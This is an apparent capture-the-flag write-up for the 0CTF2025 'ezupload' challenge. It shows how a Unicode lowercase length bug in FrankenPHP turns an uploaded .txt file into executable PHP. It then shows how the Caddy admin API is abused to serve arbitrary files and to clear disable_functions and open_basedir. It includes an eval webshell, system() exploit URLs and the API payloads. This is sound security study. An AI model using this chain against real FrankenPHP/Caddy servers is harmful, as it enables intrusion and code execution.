<!-- 来源：https://ghproxy.net/https://raw.githubusercontent.com/sofianeelhor/0ctf2025-wu/main/wu/README.md ｜ 抓取：2026-10-13 18:09 ｜ 发布：unknown -->
# Overview

> 赛事：0CTF2025 ｜ 方向：collections ｜ 原文：https://ghproxy.net/https://raw.githubusercontent.com/sofianeelhor/0ctf2025-wu/main/wu/README.md
> 发布日期：**未能从页面识别（unknown）** ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

ezupload was a very interesting web challenge from [0CTF](https://ctftime.org/event/2997/). I happened to have some time to kill that morning, which gave me the opportunity to dig into it early and secure the first blood. I even managed to remain the only solver of the challenge for the next 20 hours.
![firstblood](../images/fb_0ctf.png)

# Overview

At first glance, the application looks fairly simple and straightforward.

```php
<?php
$action = $_GET['action'] ?? '';
if ($action === 'create') {
  $filename = basename($_GET['filename'] ?? 'phpinfo.php');
  file_put_contents(realpath('.') . DIRECTORY_SEPARATOR . $filename, '<?php phpinfo(); ?>');
  echo "File created.";
} elseif ($action === 'upload') {
  if (isset($_FILES['file']) && $_FILES['file']['error'] === UPLOAD_ERR_OK) {
    $uploadFile = realpath('.') . DIRECTORY_SEPARATOR . basename($_FILES['file']['name']);
    $extension = pathinfo($uploadFile, PATHINFO_EXTENSION);
    if ($extension === 'txt') {
      if (move_uploaded_file($_FILES['file']['tmp_name'], $uploadFile)) {
        echo "File uploaded successfully.";
      }
    }
  }
} else {
  highlight_file(__FILE__);
}
```

The application exposes two main features:

- An `upload` action that allows uploading arbitrary file content, as long as the filename ends with `.txt`.
- A `create` action that lets us choose an arbitrary filename, but with a fixed content: `<?php phpinfo(); ?>`


So we assume that the goal is to achieve somehow arbitrary PHP code execution, but neither of the two features seems to be sufficient on its own. Uploading let's us control the content but not the extension, while creating let's us control the extension but not the content.

The task is clearly `how to make PHP execute our uploaded .txt file`

## phpinfo.php

The fixed create action gives a `phpinfo()` page, My first idea was thinking that this couldn’t be there by accident, if the challenge explicitly gives us access to a phpinfo page, it is very likely intentional and meant to leak something useful.

![create_phpinfo](../images/create_phpinfo.png)

and then reach `http://tq8hjxw7xj9mbv6w.instance.penguin.0ops.sjtu.cn:18080/aaa.php`

![phpinfo](../images/phpinfo.png)

The most useful informations we can extract from the phpinfo() page at this stage are:

- Server API: `FrankenPHP` -> PHP execution is handled directly by FrankenPHP/Caddy.
- DOCUMENT_ROOT: `/app/public` -> Confirms the exact directory where both uploaded and created files are stored.
- PHP version: `PHP/8.4.15` (which is very recent) -> Classic tricks such as null-byte injection are no longer applicable.
- `open_basedir` and `disable_functions` enabled -> These restrictions will matter later...

## the php dead end

What I checked in php first was the extension check
I started by trying to break the extension check or filename parsing because that’s the obvious gate.
in the challenge code we have
```php
$extension = pathinfo($uploadFile, PATHINFO_EXTENSION);
if ($extension === 'txt') { ... }
```

After going through the usual checks and trying all the obvious (and not so clever) ideas, I eventually hit a wall.
At that point, it became clear that the bug was probably not in PHP itself, but some discrepancy between the components and actually PHP.

So I pulled PHP source and looked at the `pathinfo()` function implementation at `ext/standard/string.c`

![pathinfoc](../images/pathinfoc.png)

It uses `zend_memrchr()` to look for the last ASCII `.` `(0x2E)`. That immediately ruled out the attempts i had with the "Unicode dots" and other type of separators, as they’re not even considered a dot by `pathinfo()`. 

![zmemchr](../images/zmemchr.png)

I also skimmed the `basename()` implementation in the same file, It uses `php_mblen()` and locale‑aware logic, but it still only strips actual slashes, not exotic separators. That meant no easy filename smuggling there either.

![basename](../images/basename.png)


PHP is boringly correct here...

This is where the `phpinfo()` output became crucial again. The most interesting detail at this stage was the SAPI. As soon as I saw `FrankenPHP`, I stopped digging into PHP’s pathinfo() quirks and shifted my focus to how filenames are actually interpreted and routed by FrankenPHP.

![new challenger](../images/new_challenger.png)


# FrankenPHP

[FrankenPHP](https://github.com/php/frankenphp) is a modern PHP runtime tightly integrated into the Caddy web server. Instead of relying on a traditional setup like Apache or PHP-FPM, request ruting and PHP execution are handled directly by Caddy itself (which means that file extension handling and execution logic differ from classic PHP stacks).

### execution path vs validation path


I went to FrankenPHP’s Caddy glue code. The relevant file is `frankenphp_src/cgi.go`.

Execution happens in the request pipeline, Caddy uses a split_path matcher to locate .php in the URL and set `SCRIPT_NAME/PATH_INFO`. In FrankenPHP’s `cgi.go`, the split is computed like this:


![splitpos](../images/splitpos.png)

That looks harmless for now, but it will matter later.

Then `splitCgiPath()` uses that index to slice the original path 

![splitcgi](../images/splitcgi.png)


Two key "aha" moments:
- The split happens on the lowercased path.
- The index is then used on the original path.

That only works if lowercasing never changes byte length. But in Unicode... that’s false. Some characters expand when lowercased.

Once I realized that, I searched for characters with length‑expanding lowercase, i got this idea from a chall I played in the past [DiceCTF 2022 - Blazing Fast](https://iter.ca/p/ctf/dctf22-blazingfast/)

`Ⱥ (U+023A)` is perfect because `Ⱥ (2 bytes) -> lowercases to ⱥ (3 bytes)`

So each `Ⱥ` introduces +1 byte after `strings.ToLower()`. That means the .php index computed in the lowercased string shifts to the right by one byte per `Ⱥ`, but the original string doesn’t have those extra bytes.

that's it guys, we found the bug.

## the bug

![bug](../images/bug.png)


ok, let's try it out.

![catpayload](../images/catpayload.png)

So first we create a php file with the payload
![create](../images/create.png)

then we upload
![uploadaa](../images/uploadaa.png)

and test..
![testimage](../images/image.png)

let's go! we got a "OK" 


wow that was a cool bug, now let's read the flag...

let's create a php file with
`<?php if(isset($_GET["c"])){eval($_GET["c"]);} ?>`

and read the flag with
`http://vyv2rp2cqyc8etg6.instance.penguin.0ops.sjtu.cn:18080/%C8%BA%C8%BA%C8%BA%C8%BAshell.php.txt.php?c=system("cat /flag.txt");`


![500](../images/500.png)
500?

![disable](../images/disable.png)

### disable_functions

Remember the disable_functions setting?

Well, this is where it finally matters. Getting php code execution was not the end of the challenge unfortunately (or fortunately, depending on your taste), the next step was figuring out how to work around the sandbox.

In this environment, a large set of high-impact functions is disabled, including most of the usual primitives for command execution, process spawning, environment tampering, network_access, and even the usual disable_functions / open_basedir bypasses.

`
chdir, curl_exec, curl_init, curl_multi_add_handle, curl_multi_exec, curl_multi_init,
curl_multi_remove_handle, curl_multi_select, curl_setopt, dl, error_log, exec, imap_open,
ini_alter, ini_restore, ini_set, ld, link, mail, mb_send_mail, passthru,
pcntl_alarm, pcntl_async_signals, pcntl_exec, pcntl_get_last_error, pcntl_getpriority,
pcntl_setpriority, pcntl_signal, pcntl_signal_dispatch, pcntl_signal_get_handler,
pcntl_sigprocmask, pcntl_sigtimedwait, pcntl_sigwaitinfo, pcntl_strerror,
pcntl_wait, pcntl_waitpid, pcntl_wexitstatus, pcntl_wifcontinued, pcntl_wifexited,
pcntl_wifsignaled, pcntl_wifstopped, pcntl_wstopsig, pcntl_wtermsig,
popen, proc_open, putenv, shell_exec, symlink, syslog, system
`

# getting rce

Given these restrictions, no known exploitation technique allows a direct sandbox escape all the usual process‑spawning functions were disabled, and `open_basedir` prevented me from reading outside `/app/public:/tmp`.

## caddy api

The key realization is that PHP is not the only component. FrankenPHP runs inside Caddy, and Caddy exposes an admin API on `127.0.0.1:2019`. If I can reach that API from PHP (and I can, with file_get_contents()), I can reconfigure the server

first, let's read the config

![config](../images/config.png)

The API returned the entire JSON configuration, including routes, handlers, and execution logic. This confirmed that the configuration was not only readable, but also mutable at runtime.

After spending a ridiculous amount of time digging through the (rather painful) [Caddy documentation](https://caddyserver.com/docs/) and trying various unsuccessful local experiments, I eventually found something interesting.

### abusing caddy handlers

Once I knew Caddy was in the loop, I started looking for handlers that could be abused to gain something close to code execution. One handler immediately stood out in the documentation: [templates](https://caddyserver.com/docs/modules/http.handlers.templates) (which is built-in ).

According to the docs:

- It uses Go’s text/template
- It exposes helper functions such as readFile, listFiles, env, httpInclude, and include
- It looks like SSTI, but it’s not a full template sandbox escape

Still, it was worth exploring.

#### Idea: abusing readFile via templates

If I could enable the templates handler, I could render an uploaded template file containing something like:

`{{ readFile "/flag" }}`

To achieve this, I planned to dynamically add a route similar to the following:

```json
:80 {
  handle /_tmpl/* {
    root /
    templates
    file_server
  }
}
```

Then, requesting `http://vyv2rp2cqyc8etg6.instance.penguin.0ops.sjtu.cn:18080/_tmpl/mytemplate.txt` would render the template and return the result.

### abuse caddy to bypass open_basedir

Even though PHP is sandboxed, Caddy’s file_server is Go code and does not care about open_basedir. So I injected a new route `/_fs/*` that serves files from `/`:

```php
$req = [
  "match" => [["path" => ["/_fs/*"]]],
  "handle" => [
    ["handler" => "rewrite", "uri" => "{http.request.uri.path.strip_prefix:/_fs}"],
    ["handler" => "file_server", "root" => "/", "browse" => true],
  ],
];

$ctx = stream_context_create([
  "http" => [
    "method" => "POST",
    "header" => "Content-Type: application/json\r\n",
    "content" => json_encode($req),
  ],
]);

file_get_contents("http://127.0.0.1:2019/config/apps/http/servers/srv0/routes", false, $ctx);
```


Now I can read arbitrary files

```
curl 'http://vyv2rp2cqyc8etg6.instance.penguin.0ops.sjtu.cn:18080/_fs/etc/passwd'

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
```

So far so good… but the flag wasn’t a readable file. Instead, I found an ELF binary:
`/readflag`

### re‑enable exec by editing FrankenPHP’s php.ini

At first I tried the obvious things (ini_set, putenv, etc.)… all blocked. Then I noticed something in FrankenPHP’s source:


FrankenPHP allows global php.ini overrides via the Caddy config:
`apps.frankenphp.php_ini`

This is injected before PHP starts, so it can override even `disable_functions`.

So I updated it through the admin API:

```php
$ini = [
  "disable_functions" => "",
  "open_basedir" => "/",
];

$ctx = stream_context_create([
  "http" => [
    "method" => "PUT",
    "header" => "Content-Type: application/json\r\n",
    "content" => json_encode($ini),
    "ignore_errors" => true,
  ],
]);

file_get_contents("http://127.0.0.1:2019/config/apps/frankenphp/php_ini", false, $ctx);
```

After this, in a fresh request after the server restart:
```php
var_dump(ini_get("disable_functions"), ini_get("open_basedir"));
```

```
string(0) ""
string(1) "/"
```

Both were cleared



now I can execute arbitrary code
```
curl 'http://vyv2rp2cqyc8etg6.instance.penguin.0ops.sjtu.cn:18080/%C8%BA%C8%BA%C8%BA%C8%BAshell.php.txt.php?c=system("/readflag");'

0ops{FRank3nphP_7he_MOD3rN_phP_APP_s3RV3R_b794df5bc99cdabc}
```


gg

